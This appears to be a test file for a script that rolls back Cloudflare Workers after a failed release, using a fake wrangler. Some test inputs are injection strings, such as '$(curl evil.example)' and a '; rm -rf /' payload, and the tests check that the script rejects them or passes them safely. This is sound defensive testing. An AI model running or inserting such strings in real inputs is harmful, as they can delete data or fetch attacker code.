// Offline tests for scripts/release-rollback.mjs. Wrangler is replaced by a
// fake that answers like Cloudflare; nothing leaves this machine.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { describe, it } from "node:test";
import { parse as parseToml } from "smol-toml";
import {
  CONFIRM_READS,
  CONFIRM_WAIT_MS,
  WORKERS,
  record,
  recordFile,
  restore,
  wranglerRunner,
} from "./release-rollback.mjs";

const SHA = "0123456789abcdef0123456789abcdef01234567";
const id = (n) => `00000000-0000-4000-8000-${String(n).padStart(12, "0")}`;
const names = WORKERS.production.map((worker) => worker.name);
const OLD = Object.fromEntries(names.map((name, i) => [name, id(i + 1)]));
const NEW = Object.fromEntries(names.map((name, i) => [name, id(i + 101)]));

// world.active: each Worker's active version (null: never deployed);
// refuse / unreadable / unreadableAfterRollback / noEffect / secretsChanged /
// split: Worker names.
function fakeWrangler(world) {
  const calls = [];
  const rolledBack = new Set();
  const workerOf = (args) => {
    const config = args[args.indexOf("--config") + 1];
    const env = args.includes("--env") ? args[args.indexOf("--env") + 1] : undefined;
    return [...WORKERS.production, ...WORKERS.staging].find(
      (worker) => worker.config === config && worker.env === env
    ).name;
  };
  const run = async (args) => {
    calls.push(args);
    const name = workerOf(args);
    if (args[0] === "deployments") {
      if (
        world.unreadable?.includes(name) ||
        (world.unreadableAfterRollback?.includes(name) && rolledBack.has(name))
      )
        return { code: 1, stdout: "", stderr: "✘ [ERROR] Authentication error [code: 10000]" };
      if (world.active[name] === null)
        return { code: 1, stdout: "", stderr: `✘ [ERROR] The Worker ${name} has no deployments.` };
      // world.lag[name]: reads that still list world.replaced[name], the version
      // the last change replaced (set by a rollback, or by a test for a deploy).
      const stale = world.replaced?.[name] !== undefined && world.lag?.[name] > 0;
      if (stale) world.lag[name]--;
      const shown = stale ? world.replaced[name] : world.active[name];
      const versions = world.split?.includes(name)
        ? [
            { version_id: shown, percentage: 50 },
            { version_id: id(999), percentage: 50 },
          ]
        : [{ version_id: shown, percentage: 100 }];
      return {
        code: 0,
        stdout: JSON.stringify({ id: "d", created_on: "2026-12-05T10:00:00Z", versions }),
        stderr: "",
      };
    }
    if (args[0] === "rollback") {
      if (world.refuse?.includes(name))
        return {
          code: 1,
          stdout: "⛅️ wrangler 4.149.0",
          stderr:
            "\x1b[31m✘ [ERROR] Cannot roll back | across a migration\x1b[0m\n\n🪵  Logs were written to /x.log",
        };
      rolledBack.add(name);
      if (!world.noEffect?.includes(name)) {
        world.replaced = { ...world.replaced, [name]: world.active[name] };
        world.active[name] = args[1];
      }
      const secrets = world.secretsChanged?.includes(name)
        ? "? The following secrets have changed since version x was deployed.\n"
        : "";
      return { code: 0, stdout: `${secrets}Current Version ID: ${args[1]}`, stderr: "" };
    }
    throw new Error(`unexpected wrangler call ${args.join(" ")}`);
  };
  return { run, calls };
}

function harness(world, { healthy = true, file = null } = {}) {
  const wrangler = fakeWrangler(world);
  const files = new Map(file === null ? [] : [["last-good.json", file]]);
  const out = [];
  const summary = [];
  const sleeps = [];
  let healthChecks = 0;
  const io = {
    run: wrangler.run,
    file: "last-good.json",
    sha: SHA,
    log: (line) => out.push(line),
    summary: (line) => summary.push(line),
    readFile: (name) => {
      if (!files.has(name)) throw new Error("ENOENT");
      return files.get(name);
    },
    writeFile: (name, text) => files.set(name, text),
    sleep: async (ms) => {
      sleeps.push(ms);
    },
    checkHealth: async () => {
      healthChecks++;
      return healthy;
    },
  };
  return {
    io,
    files,
    out,
    summary,
    sleeps,
    calls: wrangler.calls,
    get healthChecks() {
      return healthChecks;
    },
  };
}

const recorded = (workers = OLD, target = "production") =>
  JSON.stringify({ target, workers: { ...workers } });
const rollbacks = (h) => h.calls.filter((args) => args[0] === "rollback");

describe("record", () => {
  it("records the active version of all 8 production Workers with their deploy selectors", async () => {
    const h = harness({ active: { ...OLD } });
    assert.equal(await record("production", h.io), 0);
    assert.equal(names.length, 8);
    assert.deepEqual(JSON.parse(h.files.get("last-good.json")), {
      target: "production",
      workers: OLD,
    });
    assert.deepEqual(h.calls[1], [
      "deployments",
      "status",
      "--json",
      "--config",
      "wrangler.offload.toml",
      "--env",
      "",
    ]);
    assert.deepEqual(h.calls[2].slice(-4), ["--config", "wrangler.toml", "--env", "production"]);
  });

  it("records a Worker that was never deployed as new", async () => {
    const h = harness({ active: { ...OLD, "verifymzansi-ops-jobs": null } });
    assert.equal(await record("production", h.io), 0);
    assert.equal(JSON.parse(h.files.get("last-good.json")).workers["verifymzansi-ops-jobs"], null);
  });

  it("fails closed, writing nothing, when any answer is unreadable or unexpected", async () => {
    for (const world of [
      { active: { ...OLD }, unreadable: ["verifymzansi-rate-limiter"] },
      { active: { ...OLD }, split: ["verifymzansi"] },
      { active: { ...OLD, verifymzansi: '$(touch pwned)"; rm -rf /' } },
    ]) {
      const h = harness(world);
      assert.equal(await record("production", h.io), 1);
      assert.equal(h.files.size, 0);
      assert.match(
        h.out.join("\n"),
        /::error title=Live versions not recorded::Nothing was deployed/
      );
    }
  });
});

describe("restore", () => {
  it("rolls every changed Worker back, last deployed first, re-checks health and stays red", async () => {
    const h = harness({ active: { ...NEW } }, { file: recorded() });
    assert.equal(await restore("production", h.io), 1);
    const done = rollbacks(h);
    assert.deepEqual(
      done.map((args) => args[1]),
      [...names].reverse().map((name) => OLD[name])
    );
    for (const args of done) {
      assert.deepEqual(args.slice(2, 5), ["--message", `Automatic rollback of ${SHA}`, "--yes"]);
      assert.ok(args.includes("--config"));
    }
    assert.deepEqual(h.sleeps, [30_000]);
    assert.equal(h.healthChecks, 1);
    const text = h.out.join("\n");
    assert.match(text, /::error title=Release rolled back::8 Worker\(s\) are back/);
    assert.doesNotMatch(text, /Partial rollback/);
    const table = h.summary.join("\n");
    assert.match(
      table,
      /\| verifymzansi \| 0+-0000-4000-8000-0+103 \| 0+-0000-4000-8000-0+3 \| rolled back \|/
    );
    assert.match(table, /Database updates are not undone/);
    assert.match(table, /\*\*healthy\*\*/);
  });

  it("rolls back only the 3 Workers a partial deploy changed", async () => {
    const active = { ...OLD };
    for (const name of names.slice(0, 3)) active[name] = NEW[name];
    const h = harness({ active }, { file: recorded() });
    assert.equal(await restore("production", h.io), 1);
    assert.deepEqual(
      rollbacks(h).map((args) => args[1]),
      names
        .slice(0, 3)
        .reverse()
        .map((name) => OLD[name])
    );
    assert.equal(
      h.summary.filter((line) => line.endsWith("| unchanged |")).length,
      names.length - 3
    );
  });

  it("goes on after one refusal and reports a partial rollback naming that Worker", async () => {
    const h = harness(
      { active: { ...NEW }, refuse: ["verifymzansi-rate-limiter"] },
      { file: recorded() }
    );
    assert.equal(await restore("production", h.io), 1);
    assert.equal(rollbacks(h).length, 8);
    const text = h.out.join("\n");
    assert.match(
      text,
      /::error title=Partial rollback::Partial rollback: follow docs\/RUNBOOK.md, 'Manual rollback \(all Workers\)' for verifymzansi-rate-limiter \(refused: /
    );
    assert.match(h.summary.join("\n"), /refused: .*Cannot roll back \\\| across a migration/);
  });

  it("reports a rollback that did not take effect, or brought older secrets back", async () => {
    const h = harness(
      {
        active: { ...NEW },
        noEffect: ["verifymzansi-offload"],
        secretsChanged: ["verifymzansi"],
      },
      { file: recorded() }
    );
    assert.equal(await restore("production", h.io), 1);
    const text = h.out.join("\n");
    assert.match(text, /verifymzansi-offload \(still on 0+-0000-4000-8000-0+102\)/);
    assert.match(text, /verifymzansi \(older secret values restored: RUNBOOK step 4\)/);
    // It read the offload Worker CONFIRM_READS times, CONFIRM_WAIT_MS apart.
    assert.deepEqual(
      h.sleeps.filter((ms) => ms === CONFIRM_WAIT_MS),
      Array(CONFIRM_READS - 1).fill(CONFIRM_WAIT_MS)
    );
  });

  it("waits for Cloudflare's deployment list to catch up before calling a rollback not taken", async () => {
    // The list can still name the replaced version for a few seconds after a
    // rollback that worked.
    const h = harness(
      {
        active: { ...NEW },
        lag: { verifymzansi: 2, "verifymzansi-rate-limiter": 2, "verifymzansi-site-monitor": 1 },
      },
      { file: recorded() }
    );
    assert.equal(await restore("production", h.io), 1);
    const text = h.out.join("\n");
    assert.doesNotMatch(text, /Partial rollback/);
    assert.match(text, /::error title=Release rolled back::8 Worker\(s\) are back/);
    assert.deepEqual(h.sleeps, [...Array(5).fill(CONFIRM_WAIT_MS), 30_000]);
    // Every rollback ran before any was confirmed (one read and one rollback per
    // Worker first), so a lagging list does not delay the website's rollback.
    assert.equal(
      h.calls.findLastIndex((args) => args[0] === "rollback"),
      2 * names.length - 1
    );
  });

  it("reads a Worker that seems unchanged once more, and rolls it back if it was just deployed", async () => {
    // The ops jobs Worker was deployed just before the failure; the list still
    // names the recorded version on the first read.
    const h = harness(
      {
        active: { ...NEW },
        replaced: { "verifymzansi-ops-jobs": OLD["verifymzansi-ops-jobs"] },
        lag: { "verifymzansi-ops-jobs": 1 },
      },
      { file: recorded() }
    );
    assert.equal(await restore("production", h.io), 1);
    assert.equal(rollbacks(h).length, 8);
    // Read again only after the 7 changed Workers were rolled back.
    assert.equal(rollbacks(h).at(-1)[1], OLD["verifymzansi-ops-jobs"]);
    assert.deepEqual(h.sleeps, [CONFIRM_WAIT_MS, 30_000]);
    assert.match(h.out.join("\n"), /::error title=Release rolled back::8 Worker\(s\) are back/);
    assert.match(
      h.summary.join("\n"),
      /\| verifymzansi-ops-jobs \| 0+-0000-4000-8000-0+107 \| 0+-0000-4000-8000-0+7 \| rolled back \|/
    );
  });

  it("reads a Worker that cannot be read after its rollback CONFIRM_READS times, then reports it", async () => {
    const h = harness(
      { active: { ...NEW }, unreadableAfterRollback: ["verifymzansi-offload"] },
      { file: recorded() }
    );
    assert.equal(await restore("production", h.io), 1);
    const reads = h.calls.filter(
      (args) => args[0] === "deployments" && args.includes("wrangler.offload.toml")
    );
    assert.equal(reads.length, 1 + CONFIRM_READS);
    assert.deepEqual(h.sleeps, [...Array(CONFIRM_READS - 1).fill(CONFIRM_WAIT_MS), 30_000]);
    assert.match(
      h.out.join("\n"),
      /::error title=Partial rollback::.*verifymzansi-offload \(still on unknown \(could not read its active version \(✘ \[ERROR\] Authentication error/
    );
    assert.match(
      h.summary.join("\n"),
      /\| verifymzansi-offload \| .* \| rollback did not take effect \(live: unknown/
    );
  });

  it("writes the table and the rollback result before the health re-check, even if it never passes", async () => {
    const h = harness({ active: { ...NEW } }, { file: recorded() });
    let seen;
    h.io.checkHealth = async () => {
      seen = { summary: h.summary.join("\n"), out: h.out.join("\n") };
      throw new Error("cancelled");
    };
    assert.equal(await restore("production", h.io), 1);
    assert.match(seen.summary, /\| verifymzansi \| .* \| rolled back \|/);
    assert.match(seen.summary, /Database updates are not undone/);
    assert.match(seen.out, /::error title=Release rolled back::8 Worker\(s\) are back/);
    assert.doesNotMatch(seen.summary, /Health after the rollback/);
    assert.match(h.summary.join("\n"), /Health after the rollback: \*\*still failing\*\*/);
    assert.match(h.out.join("\n"), /::error title=Still unhealthy after rollback::/);
  });

  it("says so when health still fails after the rollback", async () => {
    const h = harness({ active: { ...NEW } }, { file: recorded(), healthy: false });
    assert.equal(await restore("production", h.io), 1);
    assert.match(h.out.join("\n"), /::error title=Still unhealthy after rollback::/);
    assert.match(h.summary.join("\n"), /\*\*still failing\*\*/);
  });

  it("has nothing to roll back when no Worker changed or a new Worker had no earlier version", async () => {
    const h = harness(
      { active: { ...OLD, "verifymzansi-ops-jobs": NEW["verifymzansi-ops-jobs"] } },
      { file: recorded({ ...OLD, "verifymzansi-ops-jobs": null }) }
    );
    assert.equal(await restore("production", h.io), 1);
    assert.equal(rollbacks(h).length, 0);
    // The 7 unchanged Workers are read once more, after one wait, before they
    // are trusted.
    assert.deepEqual(h.sleeps, [CONFIRM_WAIT_MS]);
    assert.equal(h.calls.length, 8 + 7);
    assert.equal(h.healthChecks, 1);
    assert.match(h.out.join("\n"), /::error title=Release failed::No Worker had changed/);
    assert.match(h.summary.join("\n"), /left in place: new in this release/);
  });

  it("rolls nothing back without a trustworthy record, and never to an unknown ID", async () => {
    for (const file of [
      null,
      "not json",
      recorded(OLD, "staging"),
      recorded({ ...OLD, verifymzansi: "$(curl evil.example)" }),
      recorded({ ...OLD, verifymzansi: undefined }),
    ]) {
      const h = harness({ active: { ...NEW } }, { file });
      assert.equal(await restore("production", h.io), 1);
      assert.equal(h.calls.length, 0);
      assert.match(h.out.join("\n"), /::error title=Nothing rolled back::/);
    }
  });

  it("does not put an invalid commit into the rollback message", async () => {
    const h = harness({ active: { ...NEW } }, { file: recorded() });
    h.io.sha = '"; rm -rf / #';
    await restore("production", h.io);
    assert.equal(rollbacks(h)[0][3], "Automatic rollback of a failed release");
  });

  it("covers the staging Workers the same way", async () => {
    const stagingOld = { "verifymzansi-offload-staging": id(1), "verifymzansi-staging": id(2) };
    stagingOld["verifymzansi-rate-limiter-staging"] = id(3);
    const h = harness(
      { active: { ...stagingOld, "verifymzansi-staging": id(50) } },
      { file: recorded(stagingOld, "staging") }
    );
    assert.equal(await restore("staging", h.io), 1);
    assert.deepEqual(rollbacks(h), [
      [
        "rollback",
        id(2),
        "--message",
        `Automatic rollback of ${SHA}`,
        "--yes",
        "--config",
        "wrangler.toml",
        "--env",
        "staging",
      ],
    ]);
  });
});

describe("the lists and the runner", () => {
  it("names each Worker as its wrangler configuration does", () => {
    for (const worker of [...WORKERS.production, ...WORKERS.staging]) {
      const config = parseToml(readFileSync(worker.config, "utf8"));
      const name = worker.env ? config.env[worker.env].name : config.name;
      assert.equal(name, worker.name, worker.config);
    }
  });

  it("keeps the record under the runner's temporary folder", () => {
    assert.match(
      recordFile("production", "/runner/tmp"),
      /[\\/]runner[\\/]tmp[\\/]last-good-production\.json$/
    );
  });

  it("runs wrangler without a shell, passing every value as one argument", async () => {
    const seen = [];
    const run = wranglerRunner((file, args, options, done) => {
      seen.push({ file, args, options });
      done(Object.assign(new Error("failed"), { code: 2 }), "out", "err");
    });
    const result = await run(["rollback", "$(touch pwned); x", "--message", "a b"]);
    assert.deepEqual(result, { code: 2, stdout: "out", stderr: "err" });
    assert.equal(seen[0].file, process.execPath);
    assert.match(seen[0].args[0], /wrangler[\\/]bin[\\/]wrangler\.js$/);
    assert.deepEqual(seen[0].args.slice(1), ["rollback", "$(touch pwned); x", "--message", "a b"]);
    assert.equal(seen[0].options.shell, false);
  });
});
